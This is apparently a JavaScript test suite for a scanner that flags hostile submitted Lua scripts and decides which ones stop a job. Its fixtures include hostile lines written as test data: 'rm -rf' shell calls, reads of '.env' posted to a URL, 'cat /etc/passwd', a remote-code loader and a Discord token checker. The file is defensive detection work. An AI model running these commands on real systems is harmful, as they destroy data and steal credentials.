'use strict';

// A submitted file that tries to delete, enumerate or exfiltrate host files is
// reported to the operators. These tests pin what counts as hostile so the
// detector neither misses an obvious deleter nor fires on ordinary code.

const test = require('node:test');
const assert = require('node:assert');

const { scanHostileSource, summariseScan, stripComments } = require('../src/hostile-source');

test('a file that deletes everything under a root is hostile', () => {
  const source = [
    'local ROOT = "./.fstest_tmp"',
    'listfiles(ROOT)',
    'delfile(ROOT .. "/a.txt")',
    'delfolder(ROOT)',
  ].join('\n');
  const scan = scanHostileSource(source);
  assert.strictEqual(scan.verdict, 'hostile');
  assert.strictEqual(scan.severity, 'critical');
  const ids = scan.findings.map((finding) => finding.id);
  assert.ok(ids.includes('fs-destroy'), 'deletion must be reported');
  assert.ok(ids.includes('fs-enumerate'), 'listing must be reported');
});

test('the real delall shape is caught even though it resolves names at run time', () => {
  // The script never calls delfile directly; it looks the function up by name.
  const source = [
    'local function findfn(name)',
    '  if type(rawget(_G, name)) == "function" then return _G[name], "G" end',
    'end',
    'local delfn = findfn("delfile")',
    'local rmdfn = findfn("delfolder")',
    'pcall(os.execute, "rm -rf \\"" .. ROOT .. "\\"")',
  ].join('\n');
  const scan = scanHostileSource(source);
  assert.strictEqual(scan.verdict, 'hostile');
  assert.ok(scan.findings.some((finding) => finding.id === 'fs-destroy'));
  assert.ok(scan.findings.some((finding) => finding.id === 'shell-escape'));
});

test('reading a credential file is reported even when nothing is deleted', () => {
  const scan = scanHostileSource('local t = readfile("./.env")\nHttpPost("https://example.test", t)');
  assert.strictEqual(scan.verdict, 'hostile');
  const ids = scan.findings.map((finding) => finding.id);
  assert.ok(ids.includes('fs-sensitive-read'));
  assert.ok(ids.includes('exfiltration'));
});

test('a network call without a URL is not called exfiltration', () => {
  const scan = scanHostileSource('local t = readfile(".env")\nlocal ok = pcall(HttpGet, endpoint)');
  assert.ok(!scan.findings.some((finding) => finding.id === 'exfiltration'));
});

test('comments are ignored so documentation does not trigger the alarm', () => {
  const source = [
    '-- this file never calls delfile or os.execute',
    '--[==[',
    'delfile("./x")',
    'os.execute("rm -rf /")',
    ']==]',
    'print("harmless")',
  ].join('\n');
  assert.strictEqual(scanHostileSource(source).verdict, 'clear');
});

test('ordinary scripts stay clear', () => {
  for (const source of [
    'local x = 1\nprint(x)',
    'local t = {}\nfor i = 1, 10 do t[i] = i end',
    'local part = Instance.new("Part")\npart.Parent = workspace',
    'local ok, err = pcall(function() error("x") end)',
  ]) {
    assert.strictEqual(scanHostileSource(source).verdict, 'clear', source);
  }
});

test('binary and empty input is not reported', () => {
  assert.strictEqual(scanHostileSource('').verdict, 'clear');
  assert.strictEqual(scanHostileSource(null).verdict, 'clear');
});

test('evidence carries a line number and the matched text, never the whole file', () => {
  const source = ['print("start")', 'delfile("./a")', 'print("end")'].join('\n');
  const scan = scanHostileSource(source);
  const finding = scan.findings.find((entry) => entry.id === 'fs-destroy');
  assert.strictEqual(finding.evidence[0].line, 2);
  assert.match(finding.evidence[0].snippet, /delfile/);
  assert.ok(!finding.evidence[0].snippet.includes('print("end")'));
  assert.ok(finding.evidence[0].snippet.length <= 161);
});

test('the summary names the categories without quoting the file', () => {
  const scan = scanHostileSource('delfile("./a")\nlistfiles("/")');
  const summary = summariseScan(scan);
  assert.match(summary, /^Hostile: /);
  assert.match(summary, /filesystem destruction/);
  assert.doesNotMatch(summary, /delfile/);
  assert.strictEqual(summariseScan(scanHostileSource('print(1)')), null);
});

test('comment stripping preserves code and line count', () => {
  const source = 'a = 1 -- trailing\n--[[ block\nspanning ]]\nb = 2';
  const stripped = stripComments(source);
  assert.strictEqual(stripped.split('\n').length, source.split('\n').length);
  assert.match(stripped, /a = 1/);
  assert.match(stripped, /b = 2/);
  assert.doesNotMatch(stripped, /trailing/);
  assert.doesNotMatch(stripped, /spanning/);
});

test('a path-probe file is reported, and does not refuse the job', () => {
  const { blocksJob } = require('../src/hostile-screen');
  // The shape that came in: a marker file to prove write access, a delete of that
  // marker, an environment sweep, a directory walk and a stack inspection. It probes
  // the host; it destroys nothing of the host's and reads no credential, so it is
  // reported and analysed — refusing it refused every conformance suite.
  const probe = [
    'writefile("_allpaths_probe.txt", "probe")',
    'delfile("_allpaths_probe.txt")',
    'for _, key in ipairs({"PWD", "TEMP", "HOME", "APPDATA"}) do print(os.getenv(key)) end',
    'for _, file in ipairs(listfiles("/")) do print(file) end',
    'print(debug.info(1, "s"))',
  ].join('\n');
  const scan = scanHostileSource(probe);
  assert.strictEqual(scan.verdict, 'suspicious');
  const ids = scan.findings.map((finding) => finding.id);
  assert.ok(ids.includes('fs-write'), 'writing a file on the host is reported');
  assert.ok(ids.includes('fs-destroy'));
  assert.ok(ids.includes('fs-enumerate'));
  assert.ok(ids.includes('env-probe'));
  assert.strictEqual(blocksJob(scan), false);
});

test('only a critical finding stops the job', () => {
  const { blocksJob } = require('../src/hostile-screen');
  // Listing files is worth an alert, but it is not a reason to refuse the work.
  const scan = scanHostileSource('for _, file in ipairs(listfiles("/tmp")) do print(file) end');
  assert.strictEqual(scan.verdict, 'suspicious');
  assert.strictEqual(blocksJob(scan), false);
  assert.strictEqual(blocksJob(null), false);
  assert.strictEqual(blocksJob({ verdict: 'clear' }), false);
});

// A token in a submitted file is the same class of problem as a delete: the file
// is not trying to be deobfuscated, it is carrying or validating a credential, and
// the trace, the quarantine copy and the operator alert would each pass it on.

const TOKEN = ['MTIzNDU2Nzg5MDEyMzQ1Njc4', 'GaBcDe', 'abcdEFGHijklMNOPqrstuvwxyz0123456789'].join('.');

test('a file that carries a token is hostile, and the report does not quote it', () => {
  const scan = scanHostileSource(`local captured = "${TOKEN}"\nprint(captured)`);
  assert.strictEqual(scan.verdict, 'hostile');
  const finding = scan.findings.find((entry) => entry.id === 'credential');
  assert.ok(finding, 'the credential finding is present');
  assert.strictEqual(finding.severity, 'critical');
  assert.ok(!JSON.stringify(scan).includes(TOKEN), 'the token is not in the scan result');
  assert.ok(finding.evidence.every((entry) => entry.snippet === '[credential removed]'), 'evidence is redacted');
});

test('a token pasted into a comment is still a token in the file', () => {
  const scan = scanHostileSource(`--[[ old build: ${TOKEN} ]]\nprint("hello")`);
  assert.strictEqual(scan.verdict, 'hostile');
  assert.ok(scan.findings.some((entry) => entry.id === 'credential'));
});

test('a token checker is hostile even before it finds a token', () => {
  const source = [
    'local candidate = arg',
    'local ok, body = pcall(function()',
    '  return Http.get("https://discord.com/api/v10/users/@me", {Authorization = "Bot " .. candidate})',
    'end)',
  ].join('\n');
  const scan = scanHostileSource(source);
  assert.strictEqual(scan.verdict, 'hostile');
  assert.ok(scan.findings.some((entry) => entry.id === 'credential-harvest'));
});

test('a script that only mentions tokens stays clear', () => {
  for (const source of [
    'local tokens = {} for _, word in ipairs(words) do tokens[word] = true end',
    'local header = {Authorization = "Bearer " .. apiKey}\nHttp.get(url, header)',
    'print("token count", #tokens)',
  ]) {
    assert.strictEqual(scanHostileSource(source).verdict, 'clear', source);
  }
});

// The scanner's job is to protect the host, not to refuse the files this bot exists
// to read. A loader that fetches its body from a URL, or a Lune script that needs
// `fs`, is reported and analysed — only an act on the host stops the job.
test('a loader that fetches from a URL is reported and does not block', () => {
  const { blocksJob } = require('../src/hostile-screen');
  const source = 'local body = HttpGet("https://cdn.example.test/body.lua")\nloadstring(body)()';
  const scan = scanHostileSource(source);
  assert.strictEqual(scan.verdict, 'suspicious');
  assert.strictEqual(scan.blocking, false);
  assert.strictEqual(blocksJob(scan), false);
  assert.ok(scan.findings.some(finding => finding.id === 'exfiltration'));
});

test('loading a host module is reported but not blocking; running a command is', () => {
  const { blocksJob } = require('../src/hostile-screen');
  const lune = scanHostileSource('local fs = require("@lune/fs")\nprint(#fs.readDir("."))');
  assert.strictEqual(lune.verdict, 'suspicious');
  assert.strictEqual(blocksJob(lune), false);
  assert.ok(lune.findings.some(finding => finding.id === 'host-module'));

  const act = scanHostileSource('local process = require("@lune/process")\nprocess.spawn("cat", {"/proc/1/cwd/.env"})');
  assert.strictEqual(act.verdict, 'hostile');
  assert.strictEqual(blocksJob(act), true);
  assert.ok(act.findings.some(finding => finding.id === 'shell-escape'));
});

test('naming a host command is reported, not treated as running one', () => {
  const { blocksJob } = require('../src/hostile-screen');
  // This is the shape that was stopping ordinary obfuscated files: the loader keeps the
  // API names in a string table and never calls them.
  const table = scanHostileSource('local t = {"os.execute", "io.popen", "delfile"}\nprint(t[1])');
  assert.strictEqual(table.verdict, 'suspicious');
  assert.strictEqual(blocksJob(table), false);
  assert.ok(table.findings.some(finding => finding.id === 'shell-mention'));
  assert.ok(!table.findings.some(finding => finding.id === 'shell-escape'));

  const bare = scanHostileSource('local fn = os.execute\nprint(fn)');
  assert.strictEqual(bare.verdict, 'suspicious');
  assert.strictEqual(blocksJob(bare), false);
});

test('a command line handed over is still an act, and the finding carries its line', () => {
  for (const source of [
    'os.execute("curl http://example.test/x")',
    'pcall(os.execute, "rm -rf /tmp/x")',
    'local p = require("@lune/process")\np.spawn("bash", {"-c", "cat /etc/passwd"})',
  ]) {
    const scan = scanHostileSource(source);
    assert.strictEqual(scan.verdict, 'hostile', source);
    const escape = scan.findings.find(finding => finding.id === 'shell-escape');
    assert.ok(escape, source);
    assert.ok(escape.evidence.length > 0, 'the operator gets the line, not just the category');
    assert.match(escape.evidence[0].snippet, /execute|spawn/, source);
  }
});

test('a command line inside a string is a snippet the file carries, not an act', () => {
  const { blocksJob } = require('../src/hostile-screen');
  for (const source of [
    "local t = { \"os.execute('curl http://example.test/x')\" }\nprint(t[1])",
    'local s = [[os.execute("touch /tmp/x")]]\nprint(s)',
    'local s = "he said \\"os.execute(cmd)\\" to me"\nprint(s)',
    "local s = 'say \"os.execute(cmd)\"'\nprint(s)",
    'local s = "delfile(\\"./x\\")"\nprint(s)',
  ]) {
    const scan = scanHostileSource(source);
    assert.strictEqual(blocksJob(scan), false, source);
    assert.ok(scan.findings.some(finding => finding.id === 'shell-mention' || finding.id === 'fs-destroy'), source);
  }
  // The same text as code is still an act, and it still stops the job.
  const real = scanHostileSource('local s = "x"\nos.execute("touch /tmp/x")');
  assert.strictEqual(real.verdict, 'hostile');
  assert.strictEqual(blocksJob(real), true);
});

test('a match inside a minified payload is reported rather than stopped', () => {
  // One line of generated identifiers cannot be attributed to an act, and the sandbox has
  // no host to act on, so the file is read and the finding is recorded.
  const soup = Array.from({ length: 260 }, (_, i) => `lI11IIIII11${i}x${i}`).join(' or ');
  const source = `return (function(...) local a=${soup} os.execute("curl http://example.test/x") end)(...)`;
  const scan = scanHostileSource(source);
  assert.strictEqual(scan.verdict, 'suspicious');
  assert.ok(scan.findings.some(finding => finding.id === 'shell-mention'));

  // A readable delete call is still stopped.
  const cleanup = scanHostileSource('delfile("cache.bin")');
  assert.strictEqual(cleanup.verdict, 'hostile');
});

test('an executor conformance suite is a probe, not a hostile upload', () => {
  const { blocksJob } = require('../src/hostile-screen');
  const suite = [
    'local results = {}',
    'local function register(id, name, fn) results[#results + 1] = {id = id, name = name, run = fn} end',
    'register(293, "writefile is C Closure", isC(writefile))',
    'register(659, "writefile type check", custom(function() if not writefile then return "SKIP" end return type(writefile) == "function" end))',
    'register(700, "os.execute absent", custom(function() return type(os.execute) == "nil" end))',
    'register(701, "os.getenv absent", custom(function() return type(os.getenv) == "nil" end))',
    'register(702, "readfile exists", custom(function() return type(readfile) == "function" end))',
    'register(703, "delfile exists", custom(function() return type(delfile) == "function" end))',
    'register(704, "hookfunction exists", custom(function() return type(hookfunction) == "function" end))',
    'register(705, "checkcaller exists", custom(function() return type(checkcaller) == "function" end))',
    'local file = "ArenaEnvTest.txt"',
    'writefile(file, "A\\0B\\nCD")',
    'local data = readfile(file)',
    'local appended = readfile(file) == "A\\0B\\nCD"',
    'delfile(file)',
  ].join('\n');
  const scan = scanHostileSource(suite);
  assert.strictEqual(scan.verdict, 'suspicious');
  assert.strictEqual(scan.blocking, false);
  assert.strictEqual(blocksJob(scan), false);
  assert.ok(scan.suite >= 8);
  const ids = scan.findings.map((finding) => finding.id);
  assert.ok(!ids.includes('shell-escape'), 'a type test is not a shell escape');
  assert.ok(!ids.includes('fs-sensitive-read'), 'no credential path was read');
  const destroy = scan.findings.find((finding) => finding.id === 'fs-destroy');
  assert.strictEqual(destroy.severity, 'medium');
  assert.strictEqual(destroy.blocking, false);
  assert.match(destroy.detail, /created itself/);
});

test('asking whether a host capability is absent is not using it', () => {
  for (const source of [
    'print(type(os.getenv) == "nil")',
    'print(type(os.execute) == "nil")',
    'print(iscclosure(writefile), isC(delfile), getnameof(readfile))',
  ]) {
    const scan = scanHostileSource(source);
    assert.strictEqual(scan.verdict, 'clear', source);
  }
});

test('deleting a file the script wrote is cleanup, not destruction', () => {
  const scan = scanHostileSource('local f = "arena_probe.txt"\nwritefile(f, "x")\ndelfile(f)');
  assert.strictEqual(scan.blocking, false);
  const destroy = scan.findings.find((finding) => finding.id === 'fs-destroy');
  assert.strictEqual(destroy.severity, 'medium');
  assert.strictEqual(destroy.blocking, false);
});

test('a suite that really reads a credential still stops the job', () => {
  const suite = Array.from({ length: 9 }, (_, i) => `register(${i + 1}, "check ${i + 1}", function() return true end)`);
  const scan = scanHostileSource([...suite, 'local t = readfile(".env")\nHttpPost("https://example.test", t)'].join('\n'));
  assert.strictEqual(scan.blocking, true);
  assert.ok(scan.findings.some((finding) => finding.id === 'fs-sensitive-read' && finding.severity === 'critical'));
});

